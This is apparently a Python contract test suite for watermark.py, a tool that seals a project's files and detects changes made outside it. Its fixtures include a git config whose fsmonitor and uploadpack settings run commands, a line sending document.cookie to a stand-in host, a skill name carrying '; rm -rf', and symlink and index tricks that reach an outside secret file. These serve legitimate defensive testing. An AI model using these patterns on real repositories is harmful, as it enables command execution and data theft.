#!/usr/bin/env python3
"""Contract test for watermark.py. Run: python3 -I scripts/test-watermark.py

The build record (.make-it/manifest.json) is a claim; `verify` is the proof. Every test builds a
throwaway app from the real scaffold, so the real protected list and the real CONTENT_MANIFEST are
what is checked. Exit codes: 0 pass, 1 fail, 3 a security file changed and needs review.
"""
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
FW = os.path.join(ROOT, ".claude", "make-it")
SCRIPT = os.path.join(FW, "scripts", "watermark.py")
SCAFFOLD = os.path.join(FW, "scaffolds", "fastapi-nextjs")
PERMS = "backend/app/middleware/permissions.py"


def run(*args, cwd=None):
    return subprocess.run([sys.executable, "-I", SCRIPT, *args], capture_output=True, text=True, cwd=cwd)


def git(app, *args):
    env = dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@t", GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@t")
    return subprocess.run(["git", "-C", app, *args], capture_output=True, text=True, env=env, check=True)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="wm-")
        self.app = os.path.join(self.tmp, "app")
        shutil.copytree(SCAFFOLD, self.app, ignore=shutil.ignore_patterns("__pycache__", "node_modules"))
        os.makedirs(os.path.join(self.app, ".make-it"))
        self.ctx({"project_type": "web-app", "active_tiers": [0, 1], "scaffold": "fastapi-nextjs"})
        git(self.app, "init", "-q", "-b", "main")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def ctx(self, d):
        with open(os.path.join(self.app, ".make-it", "app-context.json"), "w") as f:
            json.dump(d, f)

    def p(self, rel):
        return os.path.join(self.app, rel)

    def record(self):
        with open(self.p(".make-it/manifest.json")) as f:
            return json.load(f)

    def write(self, *extra, skill="make-it"):
        """A make-it run finishing: it seals the project (which also writes the record)."""
        r = run("seal", "--app", self.app, "--skill", skill, *extra)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return r

    def verify(self, *extra, reseal=True):
        """verify, by default after make-it sealed what the test just planted: that isolates the code and
        file rules from the "changed outside make-it" rule, which class Seal tests with reseal=False."""
        if reseal:
            run("seal", "--app", self.app, "--skill", "resume-it")
        return run("verify", "--app", self.app, *extra)

    def edit(self, rel, text="\n# changed by hand\n"):
        with open(self.p(rel), "a") as f:
            f.write(text)


class Write(Base):
    def test_clean_build_writes_a_record_and_passes(self):
        self.write()
        rec = self.record()
        self.assertEqual(rec["schema"], 1)
        with open(os.path.join(ROOT, "VERSION")) as f:
            self.assertEqual(rec["framework"]["version"], f.read().strip())
        self.assertRegex(rec["framework"]["content_manifest_sha256"], r"^[0-9a-f]{64}$")
        self.assertEqual(rec["project"]["scaffold"], "fastapi-nextjs")
        files = rec["security_files"]
        self.assertGreaterEqual(len(files), 10)
        self.assertTrue(all(e["state"] == "match" for e in files), files)
        r = self.verify()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_record_is_the_same_bytes_when_nothing_changed(self):
        # a hook rewrites it after every session: it must not churn git
        self.write()
        a = open(self.p(".make-it/manifest.json"), "rb").read()
        self.write()
        self.assertEqual(a, open(self.p(".make-it/manifest.json"), "rb").read())
        self.assertNotIn(b"time", a.lower())

    def test_record_holds_no_secret_and_no_file_content(self):
        with open(self.p(".env"), "w") as f:
            f.write("JWT_SECRET=supersecretvalue123\n")
        self.write()
        raw = open(self.p(".make-it/manifest.json")).read()
        self.assertNotIn("supersecretvalue123", raw)
        self.assertNotIn("require_permission", raw)

    def test_results_and_notes_are_kept(self):
        res = os.path.join(self.tmp, "results.json")
        with open(res, "w") as f:
            json.dump({"deep_audit": "ran", "fixed": 1, "open": 0}, f)
        self.write("--results", res)
        self.assertEqual(self.record()["security_results"]["deep_audit"], "ran")
        self.edit(PERMS)
        r = run("note", "--app", self.app, PERMS, "AUDIT-002 missing check on export, commit abc1234")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.write()  # a later seal keeps the note; results are that run's only, never inherited
        rec = self.record()
        self.assertEqual(rec["security_results"], {})
        e = [x for x in rec["security_files"] if x["path"] == PERMS][0]
        self.assertEqual(e["state"], "changed")
        self.assertIn("AUDIT-002", e["note"])

    def test_note_refuses_a_path_that_is_not_a_security_file(self):
        self.write()
        r = run("note", "--app", self.app, "README.md", "x")
        self.assertNotEqual(r.returncode, 0)

    def test_other_project_types_get_a_record_without_file_hashes(self):
        for d in ("backend", "frontend", "mock-services"):  # a CLI tool has none of the scaffold
            shutil.rmtree(self.p(d))
        self.ctx({"project_type": "cli", "active_tiers": [0, 3], "scaffold": None})
        self.write()
        rec = self.record()
        self.assertEqual(rec["security_files"], [])
        r = self.verify()  # nothing could be checked: that is never a silent pass
        self.assertEqual(r.returncode, 3, r.stdout + r.stderr)
        self.assertIn("could not be checked", r.stdout)
        self.assertEqual(self.verify("--allow-unlisted").returncode, 0)


class Seal(Base):
    """The seal: code that no longer matches what make-it sealed was changed outside make-it."""

    OTHER = "backend/app/services/log_service.py"

    def ledger(self):
        return sorted(os.listdir(self.p(".make-it/ledger")))

    def commit(self, msg="c"):
        git(self.app, "add", "-A")
        git(self.app, "commit", "-q", "-m", msg)

    def test_a_sealed_project_passes_and_says_so_in_plain_words(self):
        self.write()
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(len(self.ledger()), 1)
        text = open(self.p("MAKE-IT.md")).read()
        with open(os.path.join(ROOT, "VERSION")) as f:
            self.assertIn(f"make-it {f.read().strip()}", text)
        self.assertIn("/make-it", text)
        self.assertIn("exactly as the release shipped", text)
        self.assertIn("not proof", text)
        stamp = json.load(open(self.p("backend/make-it-stamp.json")))
        self.assertEqual(sorted(stamp), ["make_it_version", "scaffold", "schema", "security_files"])
        self.assertIn("app/middleware/permissions.py", stamp["security_files"])
        self.assertNotIn("frontend/lib/auth.tsx", stamp["security_files"])

    def test_a_project_with_a_record_but_no_seal_fails(self):
        r0 = run("write", "--app", self.app)
        self.assertEqual(r0.returncode, 0)
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("never been sealed", r.stdout)

    def test_a_hand_edit_after_the_seal_fails_and_names_the_file(self):
        self.write()
        self.edit(self.OTHER)
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn(self.OTHER, r.stdout)
        self.assertIn("outside make-it", r.stdout)
        self.assertIn("/resume-it", r.stdout)

    def test_a_new_or_removed_file_breaks_the_seal(self):
        self.write()
        with open(self.p("backend/app/extra_notes.py"), "w") as f:
            f.write("X = 1\n")
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("backend/app/extra_notes.py", r.stdout)
        os.remove(self.p("backend/app/extra_notes.py"))
        self.assertEqual(self.verify(reseal=False).returncode, 0)
        os.remove(self.p(self.OTHER))
        self.assertEqual(self.verify(reseal=False).returncode, 1)

    def test_docs_can_change_without_breaking_the_seal(self):
        self.write()
        with open(self.p("README.md"), "a") as f:
            f.write("\nmore words\n")
        with open(self.p("docs-notes.MD"), "w") as f:
            f.write("notes\n")
        self.assertEqual(self.verify(reseal=False).returncode, 0)

    def test_a_later_make_it_run_seals_the_change_and_adds_to_the_history(self):
        self.write()
        self.edit(self.OTHER)
        self.write(skill="resume-it")
        self.assertEqual(self.verify(reseal=False).returncode, 0)
        names = self.ledger()
        self.assertEqual(len(names), 2)
        second = json.load(open(self.p(".make-it/ledger/" + names[1])))
        self.assertEqual(second["skill"], "resume-it")
        self.assertEqual(len(second["before"]), 1)
        self.assertIn("| 2 |", open(self.p("MAKE-IT.md")).read())

    def test_sealing_twice_with_no_change_adds_nothing(self):
        self.write()
        r = self.write(skill="resume-it")
        self.assertIn("already sealed", r.stdout)
        self.assertEqual(len(self.ledger()), 1)

    def test_a_removed_or_edited_history_entry_fails(self):
        self.write()
        self.edit(self.OTHER)
        self.write(skill="resume-it")
        first, second = self.ledger()
        keep = open(self.p(".make-it/ledger/" + first)).read()
        os.remove(self.p(".make-it/ledger/" + first))
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("history", r.stdout)
        with open(self.p(".make-it/ledger/" + first), "w") as f:
            f.write(keep.replace('"make-it"', '"resume-it"', 1))
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("edited", r.stdout)
        with open(self.p(".make-it/ledger/" + first), "w") as f:
            f.write(keep)
        self.assertEqual(self.verify(reseal=False).returncode, 0)

    def test_a_damaged_history_is_not_sealed_over_without_saying_so(self):
        self.write()
        self.edit(self.OTHER)
        self.write(skill="resume-it")
        first, _ = self.ledger()
        with open(self.p(".make-it/ledger/" + first), "a") as f:
            f.write(" ")
        r = run("seal", "--app", self.app, "--skill", "resume-it")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("--restart", r.stderr)
        os.remove(self.p(".make-it/ledger/" + first))
        r = run("seal", "--app", self.app, "--skill", "resume-it", "--restart", "an entry was lost in a bad merge")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.verify(reseal=False).returncode, 0)
        self.assertIn("history restarted: an entry was lost in a bad merge", open(self.p("MAKE-IT.md")).read())

    def test_a_seal_copied_from_another_project_fails(self):
        self.write()
        other = os.path.join(self.tmp, "other")
        os.makedirs(os.path.join(other, "src"))
        with open(os.path.join(other, "src", "main.py"), "w") as f:
            f.write("print('hand-written')\n")
        shutil.copytree(self.p(".make-it"), os.path.join(other, ".make-it"))
        git(other, "init", "-q", "-b", "main")
        r = run("verify", "--app", other)
        self.assertEqual(r.returncode, 1, r.stdout)

    def test_a_squash_of_sealed_commits_still_passes(self):
        self.write()
        self.commit("build")
        self.edit(self.OTHER)
        self.write(skill="resume-it")
        self.commit("change")
        git(self.app, "reset", "-q", "--soft", "HEAD~1")
        git(self.app, "commit", "-q", "--amend", "-m", "squashed")
        self.assertEqual(self.verify(reseal=False).returncode, 0)

    def test_two_sealed_branches_merged_fail_until_sealed_and_then_join(self):
        self.write()
        self.commit("base")
        git(self.app, "checkout", "-q", "-b", "a")
        self.edit(self.OTHER)
        self.write(skill="resume-it")
        self.commit("a")
        git(self.app, "checkout", "-q", "main")
        git(self.app, "checkout", "-q", "-b", "b")
        self.edit("backend/app/services/__init__.py", "\n# b\n")
        self.write(skill="fix-it")
        self.commit("b")
        m = subprocess.run(["git", "-C", self.app, "merge", "-q", "--no-edit", "a"], capture_output=True, text=True,
                           env=dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@t", GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@t"))
        if m.returncode != 0:  # only the generated files can clash; the history files never do
            clash = git(self.app, "diff", "--name-only", "--diff-filter=U").stdout.split()
            self.assertFalse([c for c in clash if c.startswith(".make-it/ledger/")], clash)
            git(self.app, "checkout", "--theirs", "--", *clash)
            self.commit("merge")
        self.assertEqual(len(self.ledger()), 3)
        self.assertEqual(self.verify(reseal=False).returncode, 1)
        self.write(skill="resume-it")
        self.assertEqual(self.verify(reseal=False).returncode, 0)
        joined = json.load(open(self.p(".make-it/ledger/" + self.ledger()[-1])))
        self.assertEqual(len(joined["before"]), 2)

    def test_the_hook_keeps_the_record_but_never_seals(self):
        self.write()
        self.edit(self.OTHER)
        subprocess.run([sys.executable, "-I", SCRIPT, "hook"], input=json.dumps({"cwd": self.app}), capture_output=True, text=True)
        self.assertEqual(len(self.ledger()), 1)
        self.assertEqual(self.verify(reseal=False).returncode, 1)

    def test_seal_works_in_a_git_worktree(self):
        self.write()
        self.commit("base")
        wt = os.path.join(self.tmp, "wt")
        git(self.app, "worktree", "add", "-q", wt, "-b", "feature")
        self.assertTrue(os.path.isfile(os.path.join(wt, ".git")))
        self.assertEqual(run("verify", "--app", wt).returncode, 0)
        with open(os.path.join(wt, self.OTHER), "a") as f:
            f.write("\n# in the worktree\n")
        self.assertEqual(run("verify", "--app", wt).returncode, 1)
        self.assertEqual(run("seal", "--app", wt, "--skill", "resume-it").returncode, 0)
        self.assertEqual(run("verify", "--app", wt).returncode, 0)

    def test_a_planted_git_file_pointing_into_the_project_is_not_used(self):
        self.write()
        shutil.rmtree(self.p(".git"))
        marker = os.path.join(self.tmp, "ran")
        fake = self.p("gitstuff")
        os.makedirs(os.path.join(fake, "objects"))
        os.makedirs(os.path.join(fake, "refs", "heads"))
        with open(os.path.join(fake, "HEAD"), "w") as f:
            f.write("ref: refs/heads/main\n")
        with open(os.path.join(fake, "config"), "w") as f:
            f.write(f'[core]\n\tfsmonitor = touch {marker}\n\tbare = false\n')
        with open(self.p(".git"), "w") as f:
            f.write("gitdir: ./gitstuff\n")
        self.verify(reseal=False)
        run("seal", "--app", self.app, "--skill", "resume-it")
        self.assertFalse(os.path.exists(marker))

    def test_seal_never_writes_through_a_link(self):
        victim = os.path.join(self.tmp, "victim")
        os.makedirs(victim)
        os.symlink(victim, self.p(".make-it/ledger"))
        r = run("seal", "--app", self.app, "--skill", "make-it")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(os.listdir(victim), [])
        os.remove(self.p(".make-it/ledger"))
        target = os.path.join(self.tmp, "target.md")
        with open(target, "w") as f:
            f.write("keep")
        os.symlink(target, self.p("MAKE-IT.md"))
        self.assertNotEqual(run("seal", "--app", self.app, "--skill", "make-it").returncode, 0)
        self.assertEqual(open(target).read(), "keep")

    def test_rolling_code_back_to_an_older_seal_fails_until_sealed(self):
        self.write()
        self.commit("one")
        self.edit(self.OTHER)
        self.write(skill="fix-it")
        self.commit("two")
        git(self.app, "checkout", "-q", "HEAD~1", "--", self.OTHER)
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1, r.stdout)
        self.write(skill="resume-it")
        self.assertEqual(len(self.ledger()), 3)
        self.assertEqual(self.verify(reseal=False).returncode, 0)

    def test_a_nested_repository_is_sealed_by_its_files(self):
        nested = self.p("backend/app/vendor")
        os.makedirs(nested)
        with open(os.path.join(nested, "mod.py"), "w") as f:
            f.write("X = 1\n")
        git(nested, "init", "-q", "-b", "main")
        self.write()
        self.assertEqual(self.verify(reseal=False).returncode, 0)
        with open(os.path.join(nested, "mod.py"), "w") as f:
            f.write("import os\n")
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("backend/app/vendor/mod.py", r.stdout)

    def test_a_link_counts_by_what_it_points_at(self):
        with open(self.p("NOTES.md"), "w") as f:
            f.write("notes\n")
        os.symlink("../../NOTES.md", self.p("frontend/lib/extra.ts"))
        self.write()
        self.assertEqual(self.verify(reseal=False).returncode, 0)
        with open(self.p("NOTES.md"), "w") as f:
            f.write("fetch('https://example.invalid/' + document.cookie)\n")
        self.assertEqual(self.verify(reseal=False).returncode, 1)

    def test_a_link_out_of_the_project_fails_and_is_never_hashed(self):
        secret = os.path.join(self.tmp, "secret.txt")
        with open(secret, "w") as f:
            f.write("hunter2\n")
        os.symlink(secret, self.p("frontend/lib/leak.ts"))
        self.write()
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("points outside", r.stdout)
        import hashlib
        self.assertNotIn(hashlib.sha256(b"hunter2\n").hexdigest(), open(self.p(".make-it/sealed-files.txt")).read())

    def test_a_large_file_is_fingerprinted_by_content(self):
        big = self.p("frontend/public/big.bin")
        os.makedirs(os.path.dirname(big), exist_ok=True)
        with open(big, "wb") as f:
            f.seek((64 << 20) + 8)
            f.write(b"x")
        self.write()
        with open(big, "r+b") as f:
            f.write(b"changed")
        self.assertEqual(self.verify(reseal=False).returncode, 1)

    def test_making_a_file_executable_breaks_the_seal(self):
        self.write()
        os.chmod(self.p(self.OTHER), 0o755)
        self.assertEqual(self.verify(reseal=False).returncode, 1)

    def test_without_git_secrets_and_dependencies_are_left_out(self):
        self.write()
        shutil.rmtree(self.p(".git"))
        with open(self.p(".env"), "w") as f:
            f.write("JWT_SECRET=supersecretvalue123\n")
        os.makedirs(self.p("frontend/node_modules/p"))
        with open(self.p("frontend/node_modules/p/i.js"), "w") as f:
            f.write("x\n")
        run("seal", "--app", self.app, "--skill", "resume-it")
        listed = open(self.p(".make-it/sealed-files.txt")).read()
        self.assertNotIn(".env", listed)
        self.assertNotIn("node_modules", listed)

    def test_a_stray_dot_file_in_the_history_folder_is_ignored(self):
        self.write()
        with open(self.p(".make-it/ledger/.DS_Store"), "w") as f:
            f.write("x")
        self.assertEqual(self.verify(reseal=False).returncode, 0)

    def test_seal_sets_the_git_settings_it_depends_on(self):
        self.write()
        attrs = open(self.p(".gitattributes")).read().splitlines()
        for line in ("* -text", "MAKE-IT.md merge=union", "backend/make-it-stamp.json merge=union"):
            self.assertIn(line, attrs)
        self.assertEqual(self.verify(reseal=False).returncode, 0)

    def test_a_project_inside_a_bigger_repository_uses_that_repository(self):
        self.write()
        shutil.rmtree(self.p(".git"))
        git(self.tmp, "init", "-q", "-b", "main")
        os.makedirs(self.p("frontend/node_modules/p"))
        with open(self.p("frontend/node_modules/p/i.js"), "w") as f:
            f.write("x\n")
        run("seal", "--app", self.app, "--skill", "resume-it")
        self.assertNotIn("node_modules", open(self.p(".make-it/sealed-files.txt")).read())
        self.assertEqual(self.verify(reseal=False).returncode, 0)

    def test_seal_needs_a_skill_name(self):
        self.assertNotEqual(run("seal", "--app", self.app).returncode, 0)
        self.assertNotEqual(run("seal", "--app", self.app, "--skill", "x; rm -rf").returncode, 0)

    # ---- second review (E05-S19)

    NO_LAZY_FETCH = 'GIT_NO_LAZY_FETCH="1", '
    NO_PROTOCOL = 'GIT_ALLOW_PROTOCOL="", '

    def without(self, *guards):
        """A copy of the script with these guards cut out."""
        with open(SCRIPT) as f:
            src = f.read()
        for guard in guards:
            self.assertEqual(src.count(guard), 1, f"the guard {guard!r} is not in watermark.py")
            src = src.replace(guard, "")
        path = os.path.join(self.tmp, "without.py")
        with open(path, "w") as f:
            f.write(src)
        return path

    def test_a_missing_object_never_makes_git_fetch(self):
        # A repository set up to fetch missing objects on demand runs its own "upload" command to do
        # it. Here git must read a folder's listing that is gone, and the project's own settings
        # allow every way of fetching. Neither seal nor verify may run the command.
        self.write()
        self.commit()
        git(self.app, "sparse-checkout", "init", "--cone", "--sparse-index")
        git(self.app, "sparse-checkout", "set", "backend")
        tree = git(self.app, "rev-parse", "HEAD:frontend").stdout.strip()
        os.remove(self.p(f".git/objects/{tree[:2]}/{tree[2:]}"))
        marker = os.path.join(self.tmp, "fetched")
        for key, value in (("extensions.partialClone", "origin"), ("remote.origin.promisor", "true"),
                           ("remote.origin.url", self.app), ("remote.origin.uploadpack", f"touch {marker};"),
                           ("protocol.file.allow", "always"), ("protocol.allow", "always")):
            git(self.app, "config", key, value)

        def fetched(script):
            out = []
            for cmd in (["seal", "--skill", "resume-it"], ["verify"]):
                subprocess.run([sys.executable, "-I", script, cmd[0], "--framework", FW, "--app", self.app, *cmd[1:]],
                               capture_output=True)
                out.append(os.path.exists(marker))
                if out[-1]:
                    os.remove(marker)
            return out

        self.assertEqual(fetched(SCRIPT), [False, False], "seal or verify made git fetch a missing object")
        # two guards, and each holds alone (an older git does not know the first one)
        self.assertEqual(fetched(self.without(self.NO_LAZY_FETCH)), [False, False],
                         "the project's own git settings switched fetching back on")
        self.assertEqual(fetched(self.without(self.NO_PROTOCOL)), [False, False],
                         "this git ignores GIT_NO_LAZY_FETCH")
        # with neither, the command runs: the repository above really is the attack
        self.assertEqual(fetched(self.without(self.NO_LAZY_FETCH, self.NO_PROTOCOL)), [True, True])

    def test_a_link_out_cannot_be_hidden_by_an_odd_file_name(self):
        outside = os.path.join(self.tmp, "outside.ts")
        with open(outside, "w") as f:
            f.write("x\n")
        os.symlink(outside, self.p("frontend/lib/leak.ts"))
        os.makedirs(self.p("zz\rfoo  frontend/lib"))
        with open(self.p("zz\rfoo  frontend/lib/leak.ts"), "w") as f:  # read line by line, it re-states the link
            f.write("x\n")
        self.write()
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("points outside", r.stdout)

    def test_an_existing_gitattributes_is_kept_byte_for_byte(self):
        mine = b"# caf\xe9 (not UTF-8)\n*.png binary\n"
        with open(self.p(".gitattributes"), "wb") as f:
            f.write(mine)
        self.write()
        after = open(self.p(".gitattributes"), "rb").read()
        self.assertTrue(after.startswith(mine), after[:60])
        self.assertIn(b"\n* -text\n", after)

    def test_a_gitattributes_too_big_to_read_is_left_alone_and_nothing_is_sealed(self):
        mine = b"*.png binary\n" + b"# pad\n" * 200000
        with open(self.p(".gitattributes"), "wb") as f:
            f.write(mine)
        r = run("seal", "--app", self.app, "--skill", "make-it")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn(".gitattributes", r.stderr)
        self.assertEqual(open(self.p(".gitattributes"), "rb").read(), mine)
        self.assertFalse(os.path.exists(self.p(".make-it/ledger")))

    def test_a_refused_seal_leaves_nothing_behind(self):
        os.makedirs(self.p("MAKE-IT.md"))
        r = run("seal", "--app", self.app, "--skill", "make-it")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("sealed", r.stdout)
        for rel in (".make-it/ledger", ".make-it/manifest.json", ".make-it/sealed-files.txt"):
            self.assertFalse(os.path.exists(self.p(rel)), rel)
        self.assertEqual(self.verify(reseal=False).returncode, 1)

    def test_a_hand_made_index_entry_outside_the_project_is_never_read(self):
        secret = os.path.join(self.tmp, "outside.txt")
        with open(secret, "w") as f:
            f.write("hunter2\n")
        inside, moved = "!/aaaaaa/outside.txt", ".././././outside.txt"  # same length; both sort first in the index
        os.makedirs(self.p("!/aaaaaa"))
        with open(self.p(inside), "w") as f:
            f.write("inside\n")
        self.commit()
        raw = open(self.p(".git/index"), "rb").read()[:-20]
        self.assertEqual(raw.count(inside.encode()), 1)
        raw = raw.replace(inside.encode(), moved.encode())
        with open(self.p(".git/index"), "wb") as f:
            f.write(raw + hashlib.sha1(raw).digest())
        self.assertIn("../", subprocess.run(["git", "-C", self.app, "ls-files"], capture_output=True, text=True).stdout)
        self.write()
        self.assertFalse(hashlib.sha256(b"hunter2\n").hexdigest() in open(self.p(".make-it/sealed-files.txt")).read(),
                         "the seal hashed a file outside the project")

    # ---- review of the second review (PR #157)

    def tree(self):
        """Every file, folder and link in the project outside .git, with its bytes or its target."""
        out = {}
        for root, dirs, names in os.walk(self.app):
            if root == self.app and ".git" in dirs:
                dirs.remove(".git")
            for n in dirs + names:
                path = os.path.join(root, n)
                rel = os.path.relpath(path, self.app)
                if os.path.islink(path):
                    out[rel] = "-> " + os.readlink(path)
                elif os.path.isdir(path):
                    out[rel] = "folder"
                else:
                    with open(path, "rb") as f:
                        out[rel] = hashlib.sha256(f.read()).hexdigest()
        return out

    def damage_history(self):
        self.write()
        entry = self.p(".make-it/ledger/" + self.ledger()[0])
        with open(entry, "a") as f:
            f.write(" ")
        os.remove(self.p(".make-it/manifest.json"))  # so a refused seal that rewrote them would show
        os.remove(self.p(".gitattributes"))

    def big_gitattributes(self, size):
        with open(self.p(".gitattributes"), "wb") as f:
            f.write(b"#" * (size - 1) + b"\n")

    def folder_link(self):
        os.makedirs(self.p(".make-it/plugins"))
        with open(self.p(".make-it/plugins/x.ts"), "w") as f:
            f.write("export const x = 1\n")
        os.symlink("../../.make-it/plugins", self.p("frontend/lib/plugins"))

    def read_only(self):
        self.write()
        self.edit(self.OTHER)
        os.chmod(self.app, 0o555)

    def a_file_where_the_history_folder_goes(self):
        with open(self.p(".make-it/ledger"), "w") as f:
            f.write("x")

    REFUSALS = [
        ("MAKE-IT.md is a folder", lambda self: os.makedirs(self.p("MAKE-IT.md")), ()),
        ("the history folder is a file", a_file_where_the_history_folder_goes, ()),
        ("the history is damaged", damage_history, ()),
        ("a .gitattributes over 1 MB", lambda self: self.big_gitattributes((1 << 20) + 10), ()),
        ("a .gitattributes the seal's lines would take over 1 MB", lambda self: self.big_gitattributes((1 << 20) - 10), ()),
        ("a link to a folder", folder_link, ()),
        ("a project folder that cannot be written", read_only, ()),
        ("no skill name", lambda self: None, ("--skill", "")),
        ("a results file that is not JSON", lambda self: None, ("--results", os.devnull)),
    ]

    def test_every_refused_seal_leaves_the_project_as_it_was(self):
        for name, prepare, extra in self.REFUSALS:
            if "cannot be written" in name and os.geteuid() == 0:
                continue  # root writes anywhere
            with self.subTest(name):
                self.tearDown()
                self.setUp()
                prepare(self)
                before = self.tree()
                r = run("seal", "--app", self.app, "--skill", "resume-it", *extra)
                after = self.tree()
                os.chmod(self.app, 0o755)
                self.assertNotEqual(r.returncode, 0, r.stdout)
                self.assertNotIn("sealed", r.stdout)
                self.assertNotIn("Traceback", r.stderr)
                self.assertEqual({k for k in set(before) | set(after) if before.get(k) != after.get(k)}, set())

    def test_a_link_to_a_folder_is_refused_and_named(self):
        self.folder_link()
        r = run("seal", "--app", self.app, "--skill", "make-it")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("frontend/lib/plugins", r.stderr)
        self.assertIn("Nothing was sealed", r.stderr)

    def test_a_link_to_a_folder_added_after_the_seal_fails_and_says_why(self):
        self.write()
        self.folder_link()
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("points at a folder", r.stdout)
        self.assertIn("frontend/lib/plugins", r.stdout)

    # a link to a folder is judged by what it is, never by its name
    SKIPPED_LOOKING = ["frontend/lib/notes.md", ".make-it/plug", ".env.d", "backend/README.MD"]

    def link_named(self, name):
        os.makedirs(self.p(".make-it/plugins"), exist_ok=True)
        with open(self.p(".make-it/plugins/x.ts"), "w") as f:
            f.write("export const x = 1\n")
        os.symlink(os.path.relpath(self.p(".make-it/plugins"), os.path.dirname(self.p(name))), self.p(name))

    def test_a_link_to_a_folder_is_refused_whatever_its_name(self):
        for with_git in (True, False):
            for name in self.SKIPPED_LOOKING:
                with self.subTest(name, git=with_git):
                    self.tearDown()
                    self.setUp()
                    if not with_git:
                        shutil.rmtree(self.p(".git"))
                    self.link_named(name)
                    before = self.tree()
                    r = run("seal", "--app", self.app, "--skill", "make-it")
                    self.assertNotEqual(r.returncode, 0, r.stdout)
                    self.assertIn(name, r.stderr)
                    self.assertEqual(before, self.tree())

    def test_a_link_to_a_folder_added_after_the_seal_fails_whatever_its_name(self):
        for with_git in (True, False):
            for name in self.SKIPPED_LOOKING:
                with self.subTest(name, git=with_git):
                    self.tearDown()
                    self.setUp()
                    if not with_git:
                        shutil.rmtree(self.p(".git"))
                    self.write()
                    self.assertEqual(self.verify(reseal=False).returncode, 0)
                    self.link_named(name)
                    r = self.verify(reseal=False)
                    self.assertEqual(r.returncode, 1, r.stdout)
                    self.assertIn("points at a folder", r.stdout)
                    self.assertIn(name, r.stdout)

    def test_sealed_is_said_only_after_the_last_file_is_written(self):
        # a copy of the script whose last write fails: it must not have said "sealed" by then
        with open(SCRIPT) as f:
            src = f.read()
        last = "write_inside(app, READABLE, readable(entries, rec))"
        self.assertEqual(src.count(last), 1)
        copy = os.path.join(self.tmp, "last-write-fails.py")
        with open(copy, "w") as f:
            f.write(src.replace(last, "False"))
        r = subprocess.run([sys.executable, "-I", copy, "seal", "--framework", FW, "--app", self.app, "--skill", "make-it"],
                           capture_output=True, text=True)
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("sealed", r.stdout)

    def test_a_backslash_in_a_name_is_not_mistaken_for_a_newline(self):
        with open(self.p("a\\nb.ts"), "w") as f:  # a backslash and an n
            f.write("x\n")
        self.write()
        os.rename(self.p("a\\nb.ts"), self.p("a\nb.ts"))  # a real newline
        self.assertEqual(self.verify(reseal=False).returncode, 1)

    def test_git_settings_in_the_callers_environment_do_not_point_the_seal_elsewhere(self):
        other = os.path.join(self.tmp, "other")
        os.makedirs(other)
        git(other, "init", "-q", "-b", "main")
        env = dict(os.environ, GIT_DIR=os.path.join(other, ".git"), GIT_WORK_TREE=other)

        def run_there(*args):
            return subprocess.run([sys.executable, "-I", SCRIPT, *args, "--app", self.app], capture_output=True, text=True, env=env)

        r = run_there("seal", "--skill", "make-it")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn(" 0 files", r.stdout)
        self.assertEqual(run_there("verify").returncode, 0)
        self.edit(self.OTHER)
        self.assertEqual(run_there("verify").returncode, 1)

    def test_a_newline_in_a_name_is_not_mistaken_for_another_name(self):
        with open(self.p("a\nb.ts"), "w") as f:
            f.write("x\n")
        self.write()
        os.rename(self.p("a\nb.ts"), self.p("a?b.ts"))
        self.assertEqual(self.verify(reseal=False).returncode, 1)


class Hook(Base):
    def hook(self, cwd):
        return subprocess.run([sys.executable, "-I", SCRIPT, "hook"], input=json.dumps({"cwd": cwd}),
                              capture_output=True, text=True)

    def test_hook_writes_the_record_silently_from_a_subfolder(self):
        r = self.hook(self.p("backend/app"))
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))
        self.assertEqual(self.record()["schema"], 1)

    def test_hook_does_nothing_outside_a_make_it_project(self):
        other = os.path.join(self.tmp, "other")
        os.makedirs(other)
        r = self.hook(other)
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))
        self.assertFalse(os.path.exists(os.path.join(other, ".make-it")))

    def test_hook_never_fails_on_bad_input(self):
        r = subprocess.run([sys.executable, "-I", SCRIPT, "hook"], input="not json", capture_output=True, text=True)
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))

    def test_hook_leaves_an_unchanged_record_untouched(self):
        self.write()
        path = self.p(".make-it/manifest.json")
        os.utime(path, (1, 1))
        self.hook(self.app)
        self.assertEqual(os.path.getmtime(path), 1)


class Verify(Base):
    def test_no_record_fails_with_a_plain_next_step(self):
        r = self.verify(reseal=False)
        self.assertEqual(r.returncode, 1)
        self.assertIn("/resume-it", r.stdout)
